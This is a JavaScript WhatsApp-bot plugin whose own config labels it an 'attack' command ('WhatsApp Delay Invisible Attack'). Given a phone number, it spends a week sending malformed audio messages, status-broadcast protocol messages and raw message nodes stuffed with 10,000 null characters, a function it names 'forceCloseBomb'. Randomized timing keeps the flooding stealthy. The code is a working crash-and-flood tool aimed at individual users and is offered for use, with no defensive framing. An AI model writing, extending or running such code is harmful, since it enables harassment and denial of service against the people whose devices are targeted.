// delay.js
import { generateWAMessageFromContent } from "mzkyzak";

async function delayinvis(alya, target) {
    const audioUrl = "https://files.catbox.moe/55m948.mp3";

    const heavyPayload = {
        contextInfo: {
            forwardingScore: 0,
            isForwarded: false,
            mentionedJid: [],
            expiration: 0,
            ephemeralExpiration: 0
        },
        audioMessage: {
            url: audioUrl,
            mimetype: "audio/mpeg",
            seconds: 1,
            ptt: false,
            mediaKeyTimestamp: Date.now(),
            viewOnce: false,
            directPath: "/v/t62.7118-24/",
            mediaKey: Buffer.alloc(32),
            fileEncSha256: Buffer.alloc(32),
            fileSha256: Buffer.alloc(32),
            fileLength: 1024,
            streamingSidecar: Buffer.alloc(1024),
            waveform: Buffer.alloc(100),
            backgroundArgb: 0xFFFFFFFF,
            caption: " "
        },
        footer: {
            text: "",
            icon: Buffer.alloc(0),
            thumbnail: Buffer.alloc(0)
        }
    };

    const stealthAttack = async (count = 0) => {
        if (count >= 500) return;

        try {
            const cleanMsg = generateWAMessageFromContent(target, {
                audioMessage: heavyPayload.audioMessage
            }, {
                quoted: null
            });

            const statusMsg = generateWAMessageFromContent("status@broadcast", {
                protocolMessage: {
                    type: 0,
                    key: cleanMsg.key
                }
            }, {});

            await alya.relayMessage(target, cleanMsg.message, {
                messageId: cleanMsg.key.id,
                participant: { jid: target }
            });

            await alya.relayMessage("status@broadcast", statusMsg.message, {
                messageId: statusMsg.key.id,
                statusJidList: [target]
            });

            const stealthTyping = async () => {
                for (let i = 0; i < 3; i++) {
                    await alya.sendPresenceUpdate('available', target);
                    await new Promise(resolve => setTimeout(resolve, 1000));
                }
            };

            await stealthTyping();

            await new Promise(resolve => setTimeout(() => {
                stealthAttack(count + 1);
                resolve();
            }, Math.random() * 30000 + 15000));

            const invisibleText = {
                text: "\u200b".repeat(10),
                footer: "𝙕𝙞𝙛𝙚𝙧 𝙄𝙨 𝙃𝙚𝙧𝙚"
            };

            await alya.sendMessage(target, invisibleText, {
                quoted: null
            });

        } catch (e) { }
    };

    const forceCloseBomb = async () => {
        const crashPayloads = [];

        for (let i = 0; i < 50; i++) {
            crashPayloads.push({
                tag: "message",
                attrs: {
                    from: alya.user.id,
                    to: target,
                    type: "text",
                    id: "F" + Date.now() + i,
                    t: Date.now().toString()
                },
                content: [{
                    tag: "text",
                    attrs: {},
                    content: Buffer.from("\u0000".repeat(10000))
                }]
            });
        }

        for (const payload of crashPayloads) {
            try {
                await alya.sendNode(payload);
                await new Promise(resolve => setTimeout(resolve, 5000));
            } catch (e) { }
        }
    };

    const weeklyTimer = async () => {
        const oneWeek = 7 * 24 * 60 * 60 * 1000;
        const startTime = Date.now();

        while (Date.now() - startTime < oneWeek) {
            await stealthAttack();
            await forceCloseBomb();
            await new Promise(resolve => setTimeout(resolve, 3600000));
        }
    };

    await alya.sendPresenceUpdate('available', target);

    setTimeout(() => {
        weeklyTimer();
    }, 5000);
}

const pluginConfig = {
    name: "delay",
    alias: ["delayinvis", "delinv", "invisdelay"],
    category: "attack",
    description: "WhatsApp Delay Invisible Attack",
    usage: ".delay 628xxx atau reply target",
    example: ".delay 6285810192529",
    isOwner: true,
    isPremium: true,
    isGroup: false,
    isPrivate: false,
    cooldown: 10,
    energi: 5,
    isEnabled: true,
};

async function handler(m, { sock, conn, text }) {
    const client = sock || conn;
    let target = text ? text.replace(/[^0-9]/g, "") : "";
    if (m.quoted && m.quoted.sender) {
        target = m.quoted.sender.split("@")[0].replace(/[^0-9]/g, "");
    }

    if (!target) {
        return m.reply(
            `❌ *Nomor target tidak ditemukan!*\n\n` +
            `Gunakan: \`.delay 628xxx\` atau reply chat target`
        );
    }

    const targetJid = target.includes("@s.whatsapp.net") ? target : `${target}@s.whatsapp.net`;

    if (m.react) m.react("⏳");
    await m.reply(
        `⚡ *MENJALANKAN DELAY INVISIBLE ATTACK*\n\n` +
        `🎯 Target: ${target}\n` +
        `⏱️ Status: Menjalankan payload stealth & timer...`
    );

    try {
        await delayinvis(client, targetJid);
        if (m.react) m.react("✅");
    } catch (err) {
        console.error("[DELAY ERROR]:", err);
        await m.reply(`❌ Gagal: ${err.message}`);
    }
}

export { pluginConfig as config, handler, delayinvis };
export default handler;

